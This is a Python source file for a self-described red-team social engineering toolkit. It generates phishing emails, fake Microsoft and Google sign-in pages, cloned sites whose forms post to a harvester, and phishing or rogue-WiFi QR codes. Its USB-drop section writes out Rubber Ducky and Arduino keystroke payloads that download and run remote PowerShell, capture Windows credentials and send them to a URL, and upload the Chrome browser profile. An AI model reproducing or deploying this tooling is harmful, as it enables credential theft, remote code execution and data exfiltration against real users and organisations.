#!/usr/bin/env python3
"""
A-TIER SOCIAL ENGINEERING MODULE
Comprehensive social engineering toolkit for red team operations.

Features:
- Phishing campaign management
- Credential harvesting page generator
- Email template engine
- Pretexting toolkit
- USB drop payloads
- QR code attacks
- Clone site generator

Author: Red Team Framework
Classification: Professional Use Only
"""

import os
import re
import json
import time
import base64
import hashlib
import random
import string
from typing import Dict, List, Any, Optional, Tuple
from dataclasses import dataclass, field
from enum import Enum
from urllib.parse import urlparse, urljoin

from core.logger import logger

# Optional imports
try:
    from jinja2 import Template, Environment, BaseLoader
    JINJA2_AVAILABLE = True
except ImportError:
    JINJA2_AVAILABLE = False

try:
    import qrcode
    QRCODE_AVAILABLE = True
except ImportError:
    QRCODE_AVAILABLE = False


class PhishingType(Enum):
    """Types of phishing attacks."""
    CREDENTIAL_HARVEST = "credential_harvest"
    PAYLOAD_DELIVERY = "payload_delivery"
    REDIRECT = "redirect"
    CLONE = "clone"


class TemplateCategory(Enum):
    """Email template categories."""
    CORPORATE = "corporate"
    IT_SUPPORT = "it_support"
    HR = "hr"
    FINANCIAL = "financial"
    SECURITY_ALERT = "security_alert"
    PASSWORD_RESET = "password_reset"
    DOCUMENT_SHARE = "document_share"


@dataclass
class PhishingCampaign:
    """Represents a phishing campaign."""
    id: str
    name: str
    phishing_type: PhishingType
    target_url: str
    redirect_url: str = ""
    template: str = ""
    created_at: float = field(default_factory=time.time)
    targets: List[Dict] = field(default_factory=list)
    clicks: List[Dict] = field(default_factory=list)
    submissions: List[Dict] = field(default_factory=list)
    
    def to_dict(self) -> Dict:
        return {
            'id': self.id,
            'name': self.name,
            'type': self.phishing_type.value,
            'target_url': self.target_url,
            'created_at': self.created_at,
            'stats': {
                'targets': len(self.targets),
                'clicks': len(self.clicks),
                'submissions': len(self.submissions)
            }
        }


# ==================== EMAIL TEMPLATES ====================

class EmailTemplates:
    """Pre-built email templates for phishing campaigns."""
    
    TEMPLATES = {
        TemplateCategory.PASSWORD_RESET: {
            'name': 'Password Reset Required',
            'subject': 'Action Required: Password Reset for Your Account',
            'body': '''
<html>
<body style="font-family: Arial, sans-serif; line-height: 1.6; color: #333;">
<div style="max-width: 600px; margin: 0 auto; padding: 20px;">
    <div style="background: #f8f9fa; padding: 20px; text-align: center;">
        <h2 style="color: #0066cc;">{{ company_name }}</h2>
    </div>
    <div style="padding: 30px 20px;">
        <p>Dear {{ first_name }},</p>
        <p>We detected unusual activity on your account and have temporarily locked it as a security precaution.</p>
        <p>To regain access to your account, please reset your password by clicking the button below:</p>
        <div style="text-align: center; margin: 30px 0;">
            <a href="{{ phishing_url }}" style="background: #0066cc; color: white; padding: 12px 30px; text-decoration: none; border-radius: 5px; display: inline-block;">Reset Password</a>
        </div>
        <p style="color: #666; font-size: 12px;">If you did not request this reset, please contact IT support immediately.</p>
        <p>Best regards,<br>{{ company_name }} Security Team</p>
    </div>
    <div style="background: #f8f9fa; padding: 15px; text-align: center; font-size: 11px; color: #666;">
        This is an automated security notification.
    </div>
</div>
</body>
</html>
'''
        },
        TemplateCategory.IT_SUPPORT: {
            'name': 'IT Support - System Update',
            'subject': 'Important: System Update Required',
            'body': '''
<html>
<body style="font-family: Arial, sans-serif; line-height: 1.6; color: #333;">
<div style="max-width: 600px; margin: 0 auto; padding: 20px;">
    <div style="background: #2c3e50; padding: 20px; text-align: center;">
        <h2 style="color: white;">{{ company_name }} IT Support</h2>
    </div>
    <div style="padding: 30px 20px;">
        <p>Hello {{ first_name }},</p>
        <p>As part of our ongoing security improvements, we are requiring all employees to verify their credentials.</p>
        <p>Please click the link below to complete the verification process:</p>
        <div style="text-align: center; margin: 30px 0;">
            <a href="{{ phishing_url }}" style="background: #27ae60; color: white; padding: 12px 30px; text-decoration: none; border-radius: 5px; display: inline-block;">Verify Account</a>
        </div>
        <p><strong>Note:</strong> This verification must be completed by {{ deadline }} to avoid service interruption.</p>
        <p>Thank you for your cooperation.</p>
        <p>IT Support Team<br>{{ company_name }}</p>
    </div>
</div>
</body>
</html>
'''
        },
        TemplateCategory.DOCUMENT_SHARE: {
            'name': 'Shared Document',
            'subject': '{{ sender_name }} shared a document with you',
            'body': '''
<html>
<body style="font-family: Arial, sans-serif; line-height: 1.6; color: #333;">
<div style="max-width: 600px; margin: 0 auto; padding: 20px;">
    <div style="padding: 30px 20px; text-align: center;">
        <div style="width: 80px; height: 80px; background: #4285f4; color: white; border-radius: 50%; display: flex; align-items: center; justify-content: center; margin: 0 auto 20px; font-size: 32px; font-weight: bold;">F</div>
        <h2>{{ sender_name }} shared a file with you</h2>
        <p style="color: #666;">{{ document_name }} (1.2 MB)</p>
        <div style="background: #f5f5f5; padding: 20px; margin: 20px 0; border-radius: 5px; border-left: 5px solid #4285f4;">
            <p style="margin: 0; font-style: italic;">"{{ message }}"</p>
        </div>
        <a href="{{ phishing_url }}" style="background: #4285f4; color: white; padding: 12px 30px; text-decoration: none; border-radius: 5px; display: inline-block; font-weight: bold;">Open in Shared Drive</a>
    </div>
</div>
</body>
</html>
'''
        },
        TemplateCategory.SECURITY_ALERT: {
            'name': 'Security Alert',
            'subject': 'Security Alert: Suspicious Login Detected',
            'body': '''
<html>
<body style="font-family: Arial, sans-serif; line-height: 1.6; color: #333;">
<div style="max-width: 600px; margin: 0 auto; padding: 20px;">
    <div style="background: #e74c3c; padding: 20px; text-align: center;">
        <h2 style="color: white;">⚠️ Security Alert</h2>
    </div>
    <div style="padding: 30px 20px;">
        <p>Hello {{ first_name }},</p>
        <p>We detected a login attempt from an unusual location:</p>
        <div style="background: #f8f9fa; padding: 15px; margin: 20px 0; border-left: 4px solid #e74c3c;">
            <p style="margin: 0;"><strong>Location:</strong> {{ location }}</p>
            <p style="margin: 0;"><strong>Device:</strong> {{ device }}</p>
            <p style="margin: 0;"><strong>Time:</strong> {{ time }}</p>
        </div>
        <p>If this was you, please verify your identity:</p>
        <div style="text-align: center; margin: 30px 0;">
            <a href="{{ phishing_url }}" style="background: #27ae60; color: white; padding: 12px 30px; text-decoration: none; border-radius: 5px; display: inline-block; margin-right: 10px;">Yes, it was me</a>
            <a href="{{ phishing_url }}" style="background: #e74c3c; color: white; padding: 12px 30px; text-decoration: none; border-radius: 5px; display: inline-block;">No, secure my account</a>
        </div>
    </div>
</div>
</body>
</html>
'''
        }
    }
    
    @classmethod
    def get_template(cls, category: TemplateCategory) -> Dict:
        """Get email template by category."""
        return cls.TEMPLATES.get(category, {})
    
    @classmethod
    def render_template(cls, category: TemplateCategory, **variables) -> Dict:
        """Render email template with variables."""
        if not JINJA2_AVAILABLE:
            return {'error': 'Jinja2 not available'}
        
        template_data = cls.get_template(category)
        if not template_data:
            return {'error': 'Template not found'}
        
        subject_template = Template(template_data['subject'])
        body_template = Template(template_data['body'])
        
        return {
            'name': template_data['name'],
            'subject': subject_template.render(**variables),
            'body': body_template.render(**variables)
        }
    
    @classmethod
    def list_templates(cls) -> List[Dict]:
        """List all available templates."""
        return [
            {'category': cat.value, 'name': data['name'], 'subject': data['subject']}
            for cat, data in cls.TEMPLATES.items()
        ]


# ==================== CREDENTIAL HARVESTER ====================

class CredentialHarvester:
    """
    Generate credential harvesting pages.
    """
    
    # Base templates for different platforms
    LOGIN_TEMPLATES = {
        'microsoft': '''
<!DOCTYPE html>
<html>
<head>
    <title>Sign in to your account</title>
    <style>
        body { font-family: 'Segoe UI', sans-serif; background: #f2f2f2; margin: 0; padding: 50px 0; }
        .container { max-width: 440px; margin: 0 auto; background: white; padding: 44px; box-shadow: 0 2px 6px rgba(0,0,0,0.2); }
        .logo { text-align: center; margin-bottom: 24px; }
        .logo img { height: 24px; }
        h1 { font-size: 24px; font-weight: 600; margin: 0 0 24px; }
        input { width: 100%; padding: 12px; margin: 8px 0; border: 1px solid #666; box-sizing: border-box; font-size: 15px; }
        button { width: 100%; padding: 12px; background: #0067b8; color: white; border: none; font-size: 15px; cursor: pointer; margin-top: 24px; }
        button:hover { background: #005a9e; }
        .links { margin-top: 24px; font-size: 13px; }
        .links a { color: #0067b8; text-decoration: none; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo"><img src="https://logincdn.msftauth.net/shared/1.0/content/images/microsoft_logo.png" alt="Microsoft"></div>
        <h1>Sign in</h1>
        <form method="POST" action="{{ action_url }}">
            <input type="email" name="email" placeholder="Email, phone, or Skype" required>
            <input type="password" name="password" placeholder="Password" required>
            <input type="hidden" name="campaign_id" value="{{ campaign_id }}">
            <button type="submit">Sign in</button>
        </form>
        <div class="links">
            <a href="#">Can't access your account?</a>
        </div>
    </div>
</body>
</html>
''',
        'google': '''
<!DOCTYPE html>
<html>
<head>
    <title>Sign in - Google Accounts</title>
    <style>
        body { font-family: 'Google Sans', Roboto, sans-serif; background: #fff; margin: 0; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { width: 450px; padding: 48px 40px; border: 1px solid #dadce0; border-radius: 8px; }
        .logo { text-align: center; margin-bottom: 16px; }
        .logo img { height: 24px; }
        h1 { font-size: 24px; font-weight: 400; text-align: center; margin: 16px 0 8px; }
        p { text-align: center; color: #5f6368; font-size: 16px; margin: 0 0 32px; }
        input { width: 100%; padding: 13px 15px; margin: 12px 0; border: 1px solid #dadce0; border-radius: 4px; font-size: 16px; box-sizing: border-box; }
        input:focus { border-color: #1a73e8; outline: none; }
        button { background: #1a73e8; color: white; border: none; padding: 10px 24px; border-radius: 4px; font-size: 14px; cursor: pointer; float: right; margin-top: 32px; }
        .links { margin-top: 24px; }
        .links a { color: #1a73e8; text-decoration: none; font-size: 14px; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo"><img src="https://www.google.com/images/branding/googlelogo/2x/googlelogo_color_272x92dp.png" height="24" alt="Google"></div>
        <h1>Sign in</h1>
        <p>Use your Google Account</p>
        <form method="POST" action="{{ action_url }}">
            <input type="email" name="email" placeholder="Email or phone" required>
            <input type="password" name="password" placeholder="Enter your password" required>
            <input type="hidden" name="campaign_id" value="{{ campaign_id }}">
            <div class="links"><a href="#">Forgot password?</a></div>
            <button type="submit">Next</button>
        </form>
    </div>
</body>
</html>
''',
        'generic': '''
<!DOCTYPE html>
<html>
<head>
    <title>{{ page_title }}</title>
    <style>
        body { font-family: Arial, sans-serif; background: #f0f2f5; margin: 0; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .container { background: white; padding: 40px; border-radius: 8px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); width: 360px; }
        .logo { text-align: center; margin-bottom: 24px; font-size: 24px; font-weight: bold; color: #1877f2; }
        h1 { font-size: 20px; text-align: center; margin: 0 0 24px; }
        input { width: 100%; padding: 14px; margin: 8px 0; border: 1px solid #ddd; border-radius: 6px; font-size: 16px; box-sizing: border-box; }
        button { width: 100%; padding: 14px; background: #1877f2; color: white; border: none; border-radius: 6px; font-size: 16px; cursor: pointer; margin-top: 16px; }
        button:hover { background: #166fe5; }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">{{ company_name }}</div>
        <h1>{{ heading }}</h1>
        <form method="POST" action="{{ action_url }}">
            <input type="text" name="username" placeholder="{{ username_label }}" required>
            <input type="password" name="password" placeholder="Password" required>
            <input type="hidden" name="campaign_id" value="{{ campaign_id }}">
            <button type="submit">{{ button_text }}</button>
        </form>
    </div>
</body>
</html>
'''
    }
    
    @classmethod
    def generate_page(cls, template: str, **variables) -> str:
        """Generate a credential harvesting page."""
        if template not in cls.LOGIN_TEMPLATES:
            template = 'generic'
        
        if JINJA2_AVAILABLE:
            tmpl = Template(cls.LOGIN_TEMPLATES[template])
            return tmpl.render(**variables)
        else:
            # Simple string replacement fallback
            html = cls.LOGIN_TEMPLATES[template]
            for key, value in variables.items():
                html = html.replace('{{ ' + key + ' }}', str(value))
                html = html.replace('{{' + key + '}}', str(value))
            return html
    
    @classmethod
    def list_templates(cls) -> List[str]:
        """List available templates."""
        return list(cls.LOGIN_TEMPLATES.keys())


# ==================== CLONE SITE GENERATOR ====================

class CloneSiteGenerator:
    """
    Clone legitimate websites for phishing.
    """
    
    async def clone(self, url: str, output_dir: str) -> Dict:
        """Clone a website."""
        try:
            import aiohttp
            from bs4 import BeautifulSoup
        except ImportError:
            return {'error': 'Required libraries not available (aiohttp, beautifulsoup4)'}
        
        result = {
            'original_url': url,
            'output_dir': output_dir,
            'files_saved': 0,
            'success': False
        }
        
        try:
            async with aiohttp.ClientSession() as session:
                async with session.get(url) as resp:
                    html = await resp.text()
            
            soup = BeautifulSoup(html, 'html.parser')
            
            # Modify forms to point to our harvester
            for form in soup.find_all('form'):
                form['action'] = '/harvest'
                form['method'] = 'POST'
                # Add hidden field for tracking
                hidden = soup.new_tag('input', type='hidden', 
                                     name='original_url', value=url)
                form.append(hidden)
            
            # Save modified HTML
            os.makedirs(output_dir, exist_ok=True)
            with open(os.path.join(output_dir, 'index.html'), 'w') as f:
                f.write(str(soup))
            
            result['files_saved'] = 1
            result['success'] = True
            
        except Exception as e:
            result['error'] = str(e)
        
        return result


# ==================== USB DROP PAYLOADS ====================

class USBDropPayloads:
    """
    Generate USB drop payloads.
    """
    
    @staticmethod
    def rubber_ducky_script(payload_type: str, **params) -> str:
        """Generate Rubber Ducky script."""
        scripts = {
            'reverse_shell': '''
DELAY 1000
GUI r
DELAY 500
STRING powershell -w hidden -ep bypass -c "IEX(New-Object Net.WebClient).DownloadString('{url}')"
ENTER
''',
            'credential_grab': '''
DELAY 1000
GUI r
DELAY 500
STRING powershell -w hidden -ep bypass -c "$creds = Get-Credential -Message 'Windows Security'; $user = $creds.UserName; $pass = $creds.GetNetworkCredential().Password; Invoke-WebRequest -Uri '{url}' -Method POST -Body @{u=$user;p=$pass}"
ENTER
''',
            'exfil_chrome': '''
DELAY 1000
GUI r
DELAY 500
STRING powershell -w hidden -c "Compress-Archive -Path $env:LOCALAPPDATA\\Google\\Chrome\\User Data\\Default -DestinationPath $env:TEMP\\chrome.zip; Invoke-WebRequest -Uri '{url}' -Method POST -InFile $env:TEMP\\chrome.zip"
ENTER
'''
        }
        
        if payload_type not in scripts:
            return ''
        
        script = scripts[payload_type]
        for key, value in params.items():
            script = script.replace('{' + key + '}', str(value))
        
        return script
    
    @staticmethod
    def hid_script(payload_type: str, **params) -> str:
        """Generate HID attack script for Arduino/Teensy."""
        scripts = {
            'windows_reverse_shell': '''
#include <Keyboard.h>

void setup() {
  delay(2000);
  Keyboard.begin();
  
  // Open Run dialog
  Keyboard.press(KEY_LEFT_GUI);
  Keyboard.press('r');
  Keyboard.releaseAll();
  delay(500);
  
  // Type PowerShell command
  Keyboard.print("powershell -w hidden -ep bypass -c \\"IEX(New-Object Net.WebClient).DownloadString('{url}')\\"");
  delay(200);
  Keyboard.press(KEY_RETURN);
  Keyboard.releaseAll();
  
  Keyboard.end();
}

void loop() {}
'''
        }
        
        if payload_type not in scripts:
            return ''
        
        script = scripts[payload_type]
        for key, value in params.items():
            script = script.replace('{' + key + '}', str(value))
        
        return script


# ==================== QR CODE ATTACKS ====================

class QRCodeAttacks:
    """
    QR code based attacks.
    """
    
    @staticmethod
    def generate_phishing_qr(url: str, output_path: str = None) -> bytes:
        """Generate QR code for phishing URL."""
        if not QRCODE_AVAILABLE:
            return b''
        
        qr = qrcode.QRCode(
            version=1,
            error_correction=qrcode.constants.ERROR_CORRECT_L,
            box_size=10,
            border=4
        )
        qr.add_data(url)
        qr.make(fit=True)
        
        img = qr.make_image(fill_color="black", back_color="white")
        
        if output_path:
            img.save(output_path)
        
        from io import BytesIO
        buffer = BytesIO()
        img.save(buffer, format='PNG')
        return buffer.getvalue()
    
    @staticmethod
    def generate_wifi_qr(ssid: str, password: str, 
                        encryption: str = 'WPA', output_path: str = None) -> bytes:
        """Generate QR code for malicious WiFi network."""
        if not QRCODE_AVAILABLE:
            return b''
        
        # WiFi QR code format
        wifi_string = f"WIFI:T:{encryption};S:{ssid};P:{password};;"
        
        qr = qrcode.QRCode(version=1, box_size=10, border=4)
        qr.add_data(wifi_string)
        qr.make(fit=True)
        
        img = qr.make_image(fill_color="black", back_color="white")
        
        if output_path:
            img.save(output_path)
        
        from io import BytesIO
        buffer = BytesIO()
        img.save(buffer, format='PNG')
        return buffer.getvalue()


# ==================== MAIN SOCIAL ENGINEERING TOOLKIT ====================

class SocialEngineeringToolkit:
    """
    A-Tier Social Engineering Framework.
    """
    
    def __init__(self):
        self.campaigns: Dict[str, PhishingCampaign] = {}
        self.email_templates = EmailTemplates()
        self.credential_harvester = CredentialHarvester()
        self.clone_generator = CloneSiteGenerator()
        self.usb_payloads = USBDropPayloads()
        self.qr_attacks = QRCodeAttacks()
    
    def create_campaign(self, name: str, phishing_type: PhishingType,
                       target_url: str, redirect_url: str = "") -> PhishingCampaign:
        """Create a new phishing campaign."""
        campaign_id = hashlib.md5(f"{name}{time.time()}".encode()).hexdigest()[:8]
        
        campaign = PhishingCampaign(
            id=campaign_id,
            name=name,
            phishing_type=phishing_type,
            target_url=target_url,
            redirect_url=redirect_url
        )
        
        self.campaigns[campaign_id] = campaign
        logger.info(f"Created campaign: {name} (ID: {campaign_id})")
        
        return campaign
    
    def add_targets(self, campaign_id: str, targets: List[Dict]) -> bool:
        """Add targets to a campaign."""
        if campaign_id not in self.campaigns:
            return False
        
        self.campaigns[campaign_id].targets.extend(targets)
        return True
    
    def record_click(self, campaign_id: str, target_id: str, ip: str, user_agent: str):
        """Record a click event."""
        if campaign_id not in self.campaigns:
            return
        
        self.campaigns[campaign_id].clicks.append({
            'target_id': target_id,
            'ip': ip,
            'user_agent': user_agent,
            'timestamp': time.time()
        })
    
    def record_submission(self, campaign_id: str, data: Dict):
        """Record a credential submission."""
        if campaign_id not in self.campaigns:
            return
        
        submission = {
            'data': data,
            'timestamp': time.time()
        }
        self.campaigns[campaign_id].submissions.append(submission)
        logger.info(f"Credential captured in campaign {campaign_id}")
    
    def generate_phishing_email(self, category: TemplateCategory, **variables) -> Dict:
        """Generate a phishing email from template."""
        return self.email_templates.render_template(category, **variables)
    
    def generate_harvester_page(self, template: str = 'generic', **kwargs) -> str:
        """Generate a credential harvesting page."""
        return self.credential_harvester.generate_page(template, **kwargs)
    
    def generate_usb_payload(self, payload_type: str, **params) -> str:
        """Generate USB drop payload."""
        return self.usb_payloads.rubber_ducky_script(payload_type, **params)
    
    def generate_qr_code(self, url: str, output_path: str = None) -> bytes:
        """Generate phishing QR code."""
        return self.qr_attacks.generate_phishing_qr(url, output_path)
    
    def get_campaign_stats(self, campaign_id: str) -> Dict:
        """Get campaign statistics."""
        if campaign_id not in self.campaigns:
            return {}
        
        campaign = self.campaigns[campaign_id]
        return {
            'id': campaign_id,
            'name': campaign.name,
            'total_targets': len(campaign.targets),
            'total_clicks': len(campaign.clicks),
            'total_submissions': len(campaign.submissions),
            'click_rate': len(campaign.clicks) / max(len(campaign.targets), 1) * 100,
            'submission_rate': len(campaign.submissions) / max(len(campaign.clicks), 1) * 100
        }
    
    def export_results(self, campaign_id: str = None) -> Dict:
        """Export campaign results."""
        if campaign_id:
            if campaign_id in self.campaigns:
                return self.campaigns[campaign_id].to_dict()
            return {}
        
        return {
            cid: c.to_dict() for cid, c in self.campaigns.items()
        }
